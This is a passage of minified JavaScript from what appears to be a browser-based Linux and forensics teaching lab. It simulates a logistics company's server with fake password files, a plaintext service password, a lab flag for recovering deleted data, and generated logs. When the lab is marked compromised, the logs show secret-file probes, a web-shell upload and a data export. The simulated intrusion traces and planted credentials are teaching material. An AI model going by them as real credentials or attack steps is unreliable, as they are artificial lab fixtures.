`}return n.join(`
`)+`
`}function Fn(e,t=1,o=340,n=5){let s=dt(n),r=[],a=_e-t*864e5,l=(t*864e5-6e5)/o,d=[["systemd[1]:",()=>`Started ${Ee(s,["Daily apt download activities","Session 412 of User ops","Cleanup of Temporary Directories","Rotate log files"])}.`,16],["CRON[41000]:",()=>`(root) CMD (${Ee(s,["cd / && run-parts --report /etc/cron.hourly","/opt/harbour-sync/bin/sync.sh","test -x /usr/sbin/anacron || run-parts /etc/cron.daily"])})`,20],["harbour-sync[1184]:",()=>Ee(s,["INFO pulled 14 manifests","INFO nothing to do","WARN depot-north responded slowly (2114 ms)","ERROR upload failed: connection timed out","INFO queue length 3","ERROR manifest 88214 has a bad checksum"]),30],["kernel:",()=>Ee(s,["[UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.77 DST=10.20.4.17 PROTO=TCP DPT=23","[UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.23 DST=10.20.4.17 PROTO=TCP DPT=445",'audit: type=1400 apparmor="ALLOWED"']),12],["systemd-resolved[612]:",()=>"Clock change detected. Flushing caches.",3],["nginx[934]:",()=>Ee(s,["reload requested","worker process 936 exited with code 0"]),4],["systemd-networkd[588]:",()=>"eth0: DHCPv4 address 10.20.4.17/24 renewed",4]];for(let c=0;c<o;c++){a+=l*(.3+s()*1.4);let h=zn(s,d.map(p=>[p,p[2]]));r.push(`${At(Math.min(a,_e-4e3))} ${e} ${h[0].replace("41000",41e3+c)} ${h[1]()}`)}return r.join(`
`)+`
`}function tr({compromised:e=!1,n:t=640}={}){let o=dt(21),n=[],s=_e-864e5,r=[["/",200,5120],["/",200,5120],["/schedule",200,8841],["/static/app.css",200,14210],["/static/app.js",200,48211],["/static/logo.svg",304,0],["/api/status",200,96],["/api/status",200,96],["/manifests?depot=north",200,15310],["/login",200,2210],["/favicon.ico",404,162],["/reports/weekly.pdf",200,220114]],a=["/wp-login.php","/.env","/phpmyadmin/","/admin","/.git/config","/backup.zip","/cgi-bin/test"],l=["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36","Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15","Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0"],d=(c,h,p,u,m)=>n.push([s,`${c} - - [${me("%d/%b/%Y:%H:%M:%S %z",s)}] "${h} HTTP/1.1" ${p} ${u} "-" "${m}"`]);for(let c=0;c<t&&(s+=864e5/t*(.2+o()*1.6),!(s>_e-6e4));c++)if(o()<.12)d(Ee(o,["203.0.113.77","198.51.100.23","203.0.113.142"]),"GET "+Ee(o,a),404,162,Ee(o,["python-requests/2.31.0","curl/7.88.1","Mozilla/5.0 zgrab/0.x"]));else{let h=Ee(o,r),p=o()<.025;d("10.20."+Ee(o,[4,4,6,9])+"."+(20+Math.floor(o()*60)),(h[0]==="/login"&&o()<.5?"POST ":"GET ")+h[0],p?500:h[1],p?580:h[2],Ee(o,l))}if(e){let c=[[2,11,40,"GET /uploads/",200,1402],[2,12,5,"POST /upload.php",200,88],[2,12,31,"GET /uploads/.thumbs.php",200,12],[2,13,2,"POST /uploads/.thumbs.php",200,431],[2,14,47,"POST /uploads/.thumbs.php",200,2210],[2,19,12,"POST /uploads/.thumbs.php",200,88120],[2,26,55,"GET /uploads/export.tar.gz",200,4811032]];for(let[h,p,u,m,f,w]of c)s=Date.UTC(2026,10,18,h,p,u),d("198.51.100.201",m,f,w,"Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/115.0");n.sort((h,p)=>h[0]-p[0])}return n.map(c=>c[1]).join(`
`)+`
`}var Un=()=>`PNG\r

\0\0\0\rIHDR\0\0\0\0\0Ð\b\0\0\0`+Oe(900,3)+"\0\0\0\0IEND®B`",Ao=(e=1200,t=4)=>"ÿØÿà\0JFIF\0\0\0H\0H\0\0"+Oe(e,t)+"ÿÙ",jn=(e="Harbourline Logistics")=>`%PDF-1.7
%âãÏÓ
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
4 0 obj
<< /Title (${e}) /Producer (DocWriter 11) >>
endobj
`+Oe(700,9)+`
startxref
1184
%%EOF
`,Oe=(e,t)=>{let o=dt(t),n="";for(let s=0;s<e;s++)n+=String.fromCharCode(Math.floor(o()*256));return n};function or(){let e=(t,o,n,s=[],r=null,a="")=>({uid:t,gid:t,group:o,groups:[o,...s],home:n,password:r,gecos:a});return{root:e(0,"root","/root",[],null,"root"),learner:e(1e3,"learner","/home/learner",["adm","sudo","analysts"],"shellschool","Learner"),ops:e(1001,"ops","/home/ops",["adm","sudo"],"Tide&Timber-88","Operations"),priya:e(1002,"priya","/home/priya",["analysts"],null,"Priya Raman"),marcus:e(1003,"marcus","/home/marcus",["analysts"],null,"Marcus Oduya"),deploy:e(1004,"deploy","/home/deploy",["www-data"],null,"Deployment"),"www-data":e(33,"www-data","/var/www",[],null,"www-data"),syslog:e(104,"syslog","/nonexistent",["adm"],null,""),nobody:e(65534,"nogroup","/nonexistent"),_groups:{root:0,adm:4,sudo:27,"www-data":33,shadow:42,analysts:1500,learner:1e3,ops:1001,priya:1002,marcus:1003,deploy:1004,syslog:104,nogroup:65534}}}var Ho=`# ~/.bashrc: executed by bash for non-login shells.

# If not running interactively, don't do anything
case $- in
    *i*) ;;
      *) return;;
esac

HISTSIZE=1000
HISTFILESIZE=2000

# colours
alias ls='ls --color=auto'
alias grep='grep --color=auto'

# some more ls aliases
alias ll='ls -alF'
alias la='ls -A'
alias l='ls -CF'
`;function Bn({host:e="files01",ip:t="10.20.4.17",missing:o=[],compromised:n=!1}={}){let s=performance.now(),r=()=>_e+(performance.now()-s),a=new pt({now:r}),l=or(),d=(g,y=10,b=12)=>Math.min(_e-54e4,_e-g*864e5+(y-9)*36e5+(b-14)*6e4),c=(g,y,b={})=>a.put(g,{data:y,mtime:b.mtime??d(b.d??40),...b}),h=(g,y={})=>a.put(g,{type:"d",mtime:d(y.d??60),...y});for(let g of["/usr","/usr/bin","/usr/sbin","/usr/lib","/usr/local","/usr/local/bin","/usr/share","/usr/share/doc","/usr/share/man","/etc","/home","/opt","/srv","/mnt","/media","/boot","/dev","/proc","/sys","/run","/var","/var/log","/var/lib","/var/cache","/var/spool","/var/spool/cron","/var/backups","/var/www"])h(g);h("/tmp",{mode:1023,d:0}),h("/var/tmp",{mode:1023}),h("/root",{mode:448}),a.put("/bin",{type:"l",target:"usr/bin",mtime:d(60)}),a.put("/sbin",{type:"l",target:"usr/sbin",mtime:d(60)}),a.put("/lib",{type:"l",target:"usr/lib",mtime:d(60)}),vo(a,o,st),c("/usr/bin/bash",it+"bash",{bin:!0,mode:493}),a.put("/usr/bin/sh",{type:"l",target:"dash",mtime:d(60)}),c("/usr/bin/dash",it+"dash",{bin:!0,mode:493}),c("/usr/bin/python3",it+"python3",{bin:!0,mode:493}),c("/usr/sbin/sshd",it,{bin:!0,mode:493}),c("/usr/sbin/nginx",it,{bin:!0,mode:493}),c("/dev/null","",{mode:438}),c("/proc/version",`Linux version 6.8.0-49-generic (buildd@lcy02) (gcc 13.2.0) #49-Ubuntu SMP PREEMPT_DYNAMIC
`),c("/proc/cpuinfo",[0,1,2,3].map(g=>`processor	: ${g}
model name	: Virtual CPU @ 2.60GHz
cpu MHz		: 2593.906
cache size	: 32768 KB
cpu cores	: 2

`).join("")),c("/proc/meminfo",`MemTotal:        4001280 kB
MemFree:         1914260 kB
MemAvailable:    2817860 kB
Buffers:          118204 kB
Cached:          1021112 kB
SwapTotal:       2097148 kB
SwapFree:        2097148 kB
`),c("/proc/uptime",`3564720.11 13892110.42
`);let p=["root","daemon","bin","sys","www-data","nobody","syslog","sshd","ops","learner","priya","marcus","deploy"];c("/etc/passwd",`root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
syslog:x:104:104::/nonexistent:/usr/sbin/nologin
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
learner:x:1000:1000:Learner,,,:/home/learner:/bin/bash
ops:x:1001:1001:Operations,,,:/home/ops:/bin/bash
priya:x:1002:1002:Priya Raman,,,:/home/priya:/bin/bash
marcus:x:1003:1003:Marcus Oduya,,,:/home/marcus:/bin/zsh
deploy:x:1004:1004:Deployment:/home/deploy:/bin/bash
`),c("/etc/group",`root:x:0:
adm:x:4:syslog,learner,ops
sudo:x:27:learner,ops
www-data:x:33:deploy
shadow:x:42:
learner:x:1000:
ops:x:1001:
priya:x:1002:
marcus:x:1003:
deploy:x:1004:
analysts:x:1500:learner,priya,marcus
`),c("/etc/shadow",p.map(g=>`${g}:${["root","learner","ops","priya","marcus","deploy"].includes(g)?"$y$j9T$simulatedhash$"+btoa(g+"x").replace(/=/g,"")+"notarealhash":"*"}:20380:0:99999:7:::`).join(`
`)+`
`,{mode:416,group:"shadow"}),c("/etc/sudoers",`Defaults	env_reset
Defaults	mail_badpass
root	ALL=(ALL:ALL) ALL
%sudo	ALL=(ALL:ALL) ALL
`,{mode:288}),c("/etc/hostname",e+`
`),c("/etc/hosts",`127.0.0.1 localhost
127.0.1.1 ${e}.harbourline.lab ${e}
10.20.4.17 files01.harbourline.lab files01
10.20.4.20 web01.harbourline.lab web01
10.20.4.60 backup01.harbourline.lab backup01
`),c("/etc/os-release",`PRETTY_NAME="Ubuntu 24.04.1 LTS"
NAME="Ubuntu"
VERSION_ID="24.04"
VERSION="24.04.1 LTS (Noble Numbat)"
ID=ubuntu
ID_LIKE=debian
`),c("/etc/resolv.conf",`nameserver 127.0.0.53
search harbourline.lab
`),c("/etc/fstab",`# <file system> <mount point> <type> <options> <dump> <pass>
/dev/vda1  /          ext4  defaults  0 1
/dev/vda15 /boot/efi  vfat  umask=0077 0 1
/dev/vdb1  /srv       ext4  defaults  0 2
`),c("/etc/timezone",`Etc/UTC
`),c("/etc/shells",`/bin/sh
/bin/bash
/usr/bin/bash
/bin/zsh
`),c("/etc/motd",`
  Harbourline Logistics. Authorised users only. Activity is logged.

`),c("/etc/crontab",`# m h dom mon dow user  command
17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly
25 6  * * *  root  run-parts --report /etc/cron.daily
*/10 * * * * root  /opt/harbour-sync/bin/sync.sh
`),c("/etc/profile",`# system-wide .profile
PATH="/usr/local/bin:/usr/bin:/bin"
export PATH
`),c("/etc/bash.bashrc",`# system-wide .bashrc
`),c("/etc/ssh/sshd_config",`# This is the sshd server system-wide configuration file.
Include /etc/ssh/sshd_config.d/*.conf

Port 22
#AddressFamily any
#ListenAddress 0.0.0.0

# Authentication:
LoginGraceTime 2m
PermitRootLogin no
#StrictModes yes
MaxAuthTries 6

PubkeyAuthentication yes
PasswordAuthentication yes
PermitEmptyPasswords no

X11Forwarding yes
PrintMotd no
Subsystem sftp /usr/lib/openssh/sftp-server
`),c("/etc/nginx/nginx.conf",`user www-data;
worker_processes auto;
pid /run/nginx.pid;

events {
    worker_connections 768;
}

http {
    include /etc/nginx/mime.types;
    access_log /var/log/nginx/access.log;
    error_log /var/log/nginx/error.log;
    include /etc/nginx/sites-enabled/*;
}
`),c("/etc/nginx/sites-available/intranet",`server {
    listen 80;
    server_name intranet.harbourline.lab;
    root /srv/www/intranet;
    index index.html;
}
`),a.put("/etc/nginx/sites-enabled/intranet",{type:"l",target:"../sites-available/intranet",mtime:d(33)}),c("/etc/apt/sources.list",`deb http://archive.ubuntu.test/ubuntu noble main universe
deb http://archive.ubuntu.test/ubuntu noble-updates main universe
`),c("/etc/logrotate.d/nginx",`/var/log/nginx/*.log {
    daily
    rotate 14
    compress
}
`);for(let g of["cron.d","cron.daily","cron.hourly","cron.weekly","ssh/sshd_config.d","default","network","ssl/certs","ssl/private"])h("/etc/"+g);a.get("/etc/ssl/private").mode=456,c("/var/log/auth.log",er(e,{compromised:n}),{owner:"syslog",group:"adm",mode:416,d:0,mtime:_e-9e5}),c("/var/log/syslog",Fn(e),{owner:"syslog",group:"adm",mode:416,mtime:_e-4e3}),c("/var/log/syslog.1",Fn(e,2,220,6),{owner:"syslog",group:"adm",mode:416,d:1}),c("/var/log/nginx/access.log",tr({compromised:n}),{owner:"www-data",group:"adm",mode:416,mtime:_e-6e4}),c("/var/log/nginx/error.log",`2026/11/18 03:12:09 [error] 936#936: *8812 open() "/srv/www/intranet/favicon.ico" failed (2: No such file or directory), client: 10.20.4.31
2026/11/18 07:41:55 [error] 936#936: *9034 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 10.20.6.44
`,{owner:"www-data",group:"adm",mode:416,d:0}),c("/var/log/dpkg.log",`2026-11-02 06:12:41 upgrade curl:amd64 8.5.0-2.3 8.5.0-2.4
2026-11-02 06:12:42 status installed curl:amd64 8.5.0-2.4
`,{d:16}),c("/var/log/wtmp",Oe(384,8),{bin:!0,d:0,group:"adm",mode:436}),c("/var/log/btmp",Oe(768,12),{bin:!0,d:0,mode:432,group:"adm"}),c("/opt/harbour-sync/README.md",`# harbour-sync

Pulls shipping manifests from the depots every ten minutes.

Owner: ops@harbourline.lab
Config: /etc/harbour-sync/sync.conf
`,{d:120}),c("/opt/harbour-sync/bin/sync.sh",`#!/bin/bash
# Pull manifests from every depot listed in the config.
source /etc/harbour-sync/sync.conf
for depot in north south east; do
    echo "syncing $depot"
done
`,{mode:493,d:44}),c("/opt/harbour-sync/VERSION",`2.8.1
`,{d:44}),c("/etc/harbour-sync/sync.conf",`# harbour-sync configuration
DEPOTS="north south east"
INTERVAL=600
LOG_LEVEL=info
API_URL=http://api.harbourline.lab/v2
API_USER=svc-sync
API_PASSWORD=Cr4ne-Lantern-19
`,{d:44}),c("/srv/www/intranet/index.html",`<!doctype html>
<html>
<head><title>Harbourline intranet</title></head>
<body>
<h1>Good morning, Harbourline</h1>
<p>Next sailing: 14:20, berth 4.</p>
</body>
</html>
`,{owner:"deploy",group:"www-data",d:12}),c("/srv/www/intranet/static/app.css",`body { font-family: sans-serif; margin: 2rem; }
`,{owner:"deploy",group:"www-data",d:30}),c("/srv/www/intranet/static/logo.svg",`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><path d="M0 8h10L8 10H2z"/></svg>
`,{owner:"deploy",group:"www-data",d:90}),h("/srv/share",{group:"analysts",mode:1533}),c("/srv/share/README.txt",`Shared folder for the analysts group.
Put finished work here. Do not store passwords.
`,{owner:"priya",group:"analysts",d:21}),c("/srv/share/shipments.csv",`id,depot,container,weight_kg,status,date
`+(()=>{let g=dt(9),y="";for(let b=0;b<60;b++)y+=`${8800+b},${Ee(g,["north","south","east","north"])},HLXU${1e5+Math.floor(g()*899999)},${900+Math.floor(g()*21e3)},${Ee(g,["delivered","delivered","delivered","in-transit","held"])},2026-11-${String(1+Math.floor(b/4)).padStart(2,"0")}
`;return y})(),{owner:"priya",group:"analysts",mode:436,d:3}),c("/var/backups/passwd.bak",a.get("/etc/passwd").data,{mode:384,d:1}),c("/usr/share/dict/words","abacus able about absent access account actor adapt address admin alarm album alert alias allow alpha anchor angle apple apply april arch archive array arrow audit author backup badge balance banner barrel basic batch beacon berth binary block board bolt border bottle bounce bridge brief browser buffer bundle cable cache canal captain cargo carrier castle chain channel chart check chief cipher circle claim client cloud coast code column command compass console container copy core course crane create credit crew crypto cursor cycle daemon data deck decode default delay delta depot detail device digit direct dock domain double draft drive driver echo edge editor effect email empty engine enter entry error escape event exact exit export extra fabric factor fetch field file filter final find finger firewall flag fleet flood floor focus folder follow force format forward frame freight front garden gate gauge ghost global grant graph green grid group guard guest habit hammer handle harbour hash header height hidden history host hotel hour".split(" ").join(`
`)+`
`,{d:300});let u={owner:"learner"};h("/home/learner",{...u,mode:488,d:0}),c("/home/learner/.bashrc",Ho,{...u,d:40}),c("/home/learner/.profile",`# ~/.profile: executed by the command interpreter for login shells.
if [ -f "$HOME/.bashrc" ]; then
    . "$HOME/.bashrc"
fi
`,{...u,d:40}),c("/home/learner/.bash_logout",`# ~/.bash_logout
`,{...u,d:40}),c("/home/learner/welcome.txt",`Welcome to ${e}, a server at Harbourline Logistics.

This is your account for the Linux 101 labs. Nothing here is real,
so you cannot break anything that matters. Try things.

Your password for sudo is: shellschool

Lost? Type "man" and a command name, or open the Command Guide.
`,{...u,d:2}),c("/home/learner/notes.txt",`things to remember
------------------
- tab completes names
- up arrow brings back the last command
- ctrl+c stops whatever is running
- q leaves the manual
`,{...u,d:2});for(let g of["Documents","Downloads","Pictures"])h("/home/learner/"+g,{...u,d:3});c("/home/learner/Documents/onboarding.txt",`Day 1: get a laptop, meet the team.
Day 2: Linux 101.
Day 3: find out where the good coffee is.
`,{...u,d:5}),c("/home/learner/Documents/server-list.txt",`files01  10.20.4.17  file shares and sync
web01    10.20.4.20  public website
backup01 10.20.4.60  nightly backups
`,{...u,d:5}),c("/home/learner/Downloads/definitely-not-a-prank.url",`[InternetShortcut]
URL=https://www.youtube.com/watch?v=dQw4w9WgXcQ
`,{...u,d:1});for(let[g,y]of[["ops",488],["priya",493],["marcus",448],["deploy",488]])h("/home/"+g,{owner:g,mode:y,d:6}),c(`/home/${g}/.bashrc`,Ho,{owner:g});c("/home/priya/todo.txt",`- check the held containers
- ask ops to clean up /srv/share
- book leave
`,{owner:"priya",d:2}),c("/home/priya/.bash_history",`ls
cd /srv/share
vim shipments.csv
exit
`,{owner:"priya",mode:384,d:1}),c("/home/ops/restart-notes.txt",`nginx: sudo systemctl restart nginx
`,{owner:"ops",d:9}),c("/root/.bashrc",Ho),c("/root/README",`You are root. Read twice, type once.
`,{d:100});let m=new Ht([{pid:1,ppid:0,cmd:"/sbin/init",name:"systemd",mem:.3,rss:13312,vsz:167648,stat:"Ss",time:"0:41"},{pid:2,ppid:0,cmd:"[kthreadd]",name:"kthreadd",mem:0,rss:0,vsz:0},{pid:17,ppid:2,cmd:"[rcu_preempt]",name:"rcu_preempt",mem:0,rss:0,vsz:0,stat:"I",time:"1:02"},{pid:18,ppid:2,cmd:"[migration/0]",name:"migration/0",mem:0,rss:0,vsz:0},{pid:84,ppid:2,cmd:"[kswapd0]",name:"kswapd0",mem:0,rss:0,vsz:0},{pid:391,cmd:"/usr/lib/systemd/systemd-journald",name:"systemd-journal",mem:.6,rss:24320,vsz:66828,stat:"Ss",time:"0:22"},{pid:588,user:"systemd+",cmd:"/usr/lib/systemd/systemd-networkd",name:"systemd-network",mem:.2,rss:9344,vsz:19004,stat:"Ss"},{pid:612,user:"systemd+",cmd:"/usr/lib/systemd/systemd-resolved",name:"systemd-resolve",mem:.3,rss:12928,vsz:21588,stat:"Ss",time:"0:09"},{pid:701,cmd:"/usr/sbin/cron -f -P",name:"cron",mem:0,rss:2816,vsz:6824,stat:"Ss"},{pid:706,user:"message+",cmd:"@dbus-daemon --system --address=systemd: --nofork",name:"dbus-daemon",rss:5120,vsz:9640,stat:"Ss"},{pid:718,user:"syslog",cmd:"/usr/sbin/rsyslogd -n -iNONE",name:"rsyslogd",rss:6272,vsz:222508,stat:"Ssl",time:"0:18"},{pid:733,cmd:"/usr/lib/systemd/systemd-logind",name:"systemd-logind",rss:8832,vsz:18152,stat:"Ss"},{pid:802,cmd:"sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups",name:"sshd",rss:8064,vsz:12020,stat:"Ss",time:"0:33"},{pid:934,cmd:"nginx: master process /usr/sbin/nginx -g daemon on; master_process on;",name:"nginx",rss:2304,vsz:11156,stat:"Ss"},{pid:936,ppid:934,user:"www-data",cmd:"nginx: worker process",name:"nginx",mem:.1,rss:5376,vsz:12880,time:"0:51"},{pid:937,ppid:934,user:"www-data",cmd:"nginx: worker process",name:"nginx",mem:.1,rss:5376,vsz:12880,time:"0:49"},{pid:1184,user:"root",cmd:"/usr/bin/python3 /opt/harbour-sync/agent.py --config /etc/harbour-sync/sync.conf",name:"harbour-sync",cpu:1.2,mem:1.4,rss:57344,vsz:214820,stat:"Ssl",time:"12:40"},{pid:1990,user:"ops",cmd:"/usr/lib/systemd/systemd --user",name:"systemd",rss:11264,vsz:20060,stat:"Ss",start:"Nov17"},{pid:2031,ppid:802,cmd:"sshd: ops [priv]",name:"sshd",rss:10240,vsz:14724,stat:"Ss",start:"Nov17"},{pid:2044,ppid:2031,user:"ops",cmd:"sshd: ops@pts/1",name:"sshd",rss:7040,vsz:14984,start:"Nov17"},{pid:2045,ppid:2044,user:"ops",cmd:"-bash",name:"bash",tty:"pts/1",rss:5248,vsz:8736,stat:"Ss+",start:"Nov17"},{pid:2101,ppid:802,cmd:"sshd: learner [priv]",name:"sshd",rss:10368,vsz:14724,stat:"Ss",start:"09:14"},{pid:2113,ppid:2101,user:"learner",cmd:"sshd: learner@pts/0",name:"sshd",rss:7168,vsz:14984,start:"09:14"}],{start:4100}),f={"http://intranet.harbourline.lab/":{body:a.get("/srv/www/intranet/index.html").data},"http://intranet.harbourline.lab/tools/checklist.txt":{type:"text/plain",body:`New server checklist
--------------------
[ ] Who am I, and what may I do?   whoami; id; sudo -l
[ ] What is this machine?          hostname; uname -a; cat /etc/os-release
[ ] What is running?               ps aux; ss -tuln
[ ] Who else is here?              who; last
[ ] Is there space?                df -h; free -h
`},"http://intranet.harbourline.lab/old":{status:301,headers:{Location:"http://intranet.harbourline.lab/"},body:""},"http://api.harbourline.lab/v2/status":{type:"application/json",body:`{"status":"ok","depots":{"north":"up","south":"up","east":"degraded"},"queue":3}
`}},w={ip:t,domain:"harbourline.lab",http:f,dns:{"intranet.harbourline.lab":"10.20.4.17","api.harbourline.lab":"10.20.4.25","files01.harbourline.lab":"10.20.4.17",files01:"10.20.4.17","web01.harbourline.lab":"10.20.4.20",web01:"10.20.4.20","backup01.harbourline.lab":"10.20.4.60",backup01:"10.20.4.60"},up:["10.20.4.1","10.20.4.17","10.20.4.20","10.20.4.60","10.20.4.8"],listen:[{proto:"udp",addr:"127.0.0.53",port:53,name:"systemd-resolve",pid:612},{proto:"tcp",addr:"0.0.0.0",port:22,name:"sshd",pid:802},{proto:"tcp",addr:"0.0.0.0",port:80,name:"nginx",pid:934},{proto:"tcp",addr:"127.0.0.1",port:8712,name:"harbour-sync",pid:1184}],remote:{}};if(e!=="backup01"){let g=new pt({now:r});for(let y of["/usr","/etc","/home","/tmp","/var","/backups"])g.put(y,{type:"d",mtime:d(90)});vo(g,[],st),g.put("/home/learner",{type:"d",owner:"learner",mode:488,mtime:d(3)}),g.put("/home/learner/readme.txt",{data:`backup01 keeps nightly copies of every server.
This week's set is in /backups.
`,owner:"learner",mtime:d(3)}),g.put("/etc/hostname",{data:`backup01
`}),g.put("/etc/passwd",{data:a.get("/etc/passwd").data});for(let y=1;y<=5;y++)g.put(`/backups/files01-2026-11-${12+y}.tar.gz`,{data:"\b\0"+Oe(2e3+y*77,40+y),bin:!0,mtime:d(6-y,3,0)});g.put("/backups/SHA256SUMS",{data:`see the weekly report
`,mtime:d(1,3,5)}),w.remote={"backup01.harbourline.lab":{host:"backup01",vfs:g,users:{learner:l.learner},fingerprint:"SHA256:Qm8rT1vYwH3kLzXcN5bJfUe7dPaSgR2iOoV9tMnWlEs"},backup01:{host:"backup01",vfs:g,users:{learner:l.learner},fingerprint:"SHA256:Qm8rT1vYwH3kLzXcN5bJfUe7dPaSgR2iOoV9tMnWlEs"}}}return{vfs:a,users:l,procs:m,net:w,now:r,host:e}}var Mo=264,nr=[["ntoskrnl.exe",26,"#5e7387"],["pagefile.sys",34,"#7a8a94"],["harbour-lights.mp3",18,"#8a55d7"],["holiday-video.mp4",44,"#dc7a28"],["quarterly-report.xlsx",7,"#2e9e5b"],["contract-draft.docx",5,"#2f63c4"],["payroll-notes.txt",3,"#d23b2f"],["photo-berth4.jpg",11,"#1b87ab"]],sr=["Payroll notes, November. Do not share. Mira approved the bonus list on Monday. The archive password was changed to: SHELLSCH","OOL{deleted_is_not_gone}. Tell finance in person, not by mail. The old laptop goes back to IT on Friday, so remember to clear"," this file from it first. Emptying the recycle bin should be enough, right? (No. That is why you are in this lab.)  END OF FILE"],Gn={title:"Disk Explorer",w:940,h:580,min:[460,360],desc:"partitions blocks recover deleted files",create(e,t){let o=t.state,n=t.machine,s=n.disk??=m(),r=null,a=[],l=null,d=i("div.dk-g",{ariaLabel:"Disk blocks"}),c=i("div.dk-s"),h=i("div.dk-f"),p=i("div.dk-p"),u=i("div.dk-pi");function m(){let A=dt(12),P=Array(Mo).fill(null),_=nr.map(([S,R,v])=>({name:S,n:R,c:v,blocks:[],state:"ok"})),G=(S,R,v)=>{P[R]={f:S,k:v},S.blocks[v]=R},j=_.find(S=>S.name==="payroll-notes.txt");[141,38,207].forEach((S,R)=>G(j,S,R));let O=4;for(let S of _)if(S!==j)for(let R=0;R<S.n;R++){for(;P[O];)O++;G(S,O,R),O++,A()<.16&&(O+=Math.floor(A()*9)),O>=Mo&&(O=P.indexOf(null))}return{b:P,L:_,wiped:!1,bin:[]}}let f=A=>{let P=s.b[A];if(!P)return s.wiped,"\0".repeat(48);if(P.zero)return"\0".repeat(48);if(P.f.name==="payroll-notes.txt")return sr[P.k];let _=dt(A*31);return Array.from({length:96},()=>String.fromCharCode(33+Math.floor(_()*200))).join("")},w=[["EFI system","100 MB","FAT32",.07,"#dc7a28","Holds the boot loader. The firmware can read this simple file system, so this is where starting up begins."],["Reserved","16 MB","none",.05,"#7a8a94","A small gap the operating system keeps for itself."],["C: Harbour laptop","930 GB","NTFS",.76,"#2f7fd6","The operating system, programs and your files. The blocks below are part of this partition."],["Recovery","1 GB","NTFS",.12,"#8a55d7","A spare copy of the start-up tools, for when C: is broken."]];p.append(...w.map(([A,P,_,G,j,O])=>i("button",{type:"button",style:{flexGrow:G*100,"--c":j},onClick:S=>{for(let R of p.children)R.classList.toggle("on",R===S.currentTarget);K(u).append(i("b",{},A),` ${P}, ${_}. ${O}`),o?.set("disk.part:"+A.split(" ")[0])}},i("b",{},A),i("small",{},P)))),u.append("Disk 0: hard disk, 1 TB, GPT partition table. Click a partition.");let g=Array.from({length:Mo},(A,P)=>i("button",{type:"button","data-i":P,ariaLabel:`Block ${P}`,onClick:()=>{r=P,o?.set("disk.block"),y()}}));d.append(...g);let y=()=>{g.forEach((A,P)=>{let _=s.b[P];A.className=_?_.zero?"free":_.f.state==="ok"?"used":"ghost":"free",A.style.setProperty("--c",_&&!_.zero?_.f.c:"transparent"),r===P&&A.classList.add("sel"),a.includes(P)?(A.classList.add("pick"),A.textContent=a.indexOf(P)+1):A.textContent="",A.title=`Block ${P}: ${_&&!_.zero?_.f.state==="ok"?_.f.name:"free, but old data is still here":"free"}`}),K(h).append(i("h3",{},"Files on C:"),...s.L.filter(A=>A.state==="ok").map(A=>i("div.dk-fr",{onPointerenter:()=>b(A,!0),onPointerleave:()=>b(A,!1)},i("i",{style:{background:A.c}}),i("span",{},A.name),i("small",{},`${A.n} blocks`),i("button.ib",{type:"button",title:"Move to recycle bin",ariaLabel:`Delete ${A.name}`,onClick:()=>{if(A.name==="ntoskrnl.exe"||A.name==="pagefile.sys"){V("bad"),o?.set("disk.kernel"),t.desk.notify(`${A.name} is in use`,"The operating system needs this file, so it will not let you delete it.",{icon:"disk",kind:"bad"});return}A.state="bin",V("close"),y()}},"×"))),i("h3",{},`Recycle bin (${s.L.filter(A=>A.state==="bin").length})`),...s.L.filter(A=>A.state==="bin").map(A=>i("div.dk-fr",{},i("i",{style:{background:A.c}}),i("span",{},A.name),i("button.btn.sm",{type:"button",onClick:()=>{A.state="ok",y()}},"Restore"))),s.L.some(A=>A.state==="bin")?i("button.btn.sm.warnb",{type:"button",onClick:()=>{for(let A of s.L)A.state==="bin"&&(A.state="gone",o?.set("disk.deleted:"+A.name));V("close"),y(),t.desk.notify("Recycle bin emptied","The names are gone from the list. Look at the blocks.",{icon:"disk"})}},"Empty recycle bin"):i("p.dim",{},"Empty"),i("h3",{},"Free space"),i("button.btn.sm",{type:"button",onClick:H},"Overwrite free space")),C()},b=(A,P)=>A.blocks.forEach(_=>g[_].classList.toggle("hl",P)),C=()=>{if(K(c),r!=null){let _=s.b[r],G=f(r),j=G.replace(/[^\x20-\x7e]/g,"·"),O=/^\0+$/.test(G);c.append(i("h3",{},`Block ${r}`),i("p.dim",{},_&&!_.zero?_.f.state==="ok"?`Belongs to ${_.f.name}, part ${_.k+1}`:"Marked as free. The old contents have not been overwritten.":"Free. Nothing but zeros."),i("pre.dk-d",{},O?"00 ".repeat(48):j),i("button.btn.sm",{type:"button",disabled:a.includes(r)||a.length>5,onClick:()=>{a.push(r),V("snap"),y()}},"Add to recovery"))}else c.append(i("h3",{},"Block"),i("p.dim",{},"Click any square to read what is stored there. Hatched squares are free, but still hold old data."));let A=i("ol.dk-o",{},a.map((_,G)=>{let j=i("li",{onPointerdown:O=>{if(O.target.closest("button"))return;let S=j.offsetHeight+4,R=G;$e(O,{start:()=>j.classList.add("dragging"),move:(v,k)=>{j.style.transform=`translateY(${k}px)`,R=Math.max(0,Math.min(a.length-1,Math.round(G+k/S)))},end:(v,k)=>{k&&(a.splice(R,0,a.splice(G,1)[0]),V("snap")),y()}})}},i("b",{},G+1),i("span",{},`Block ${_}`),i("small",{},f(_).replace(/[^\x20-\x7e]/g,"·").slice(0,16)),i("button.ib",{type:"button",ariaLabel:"Move 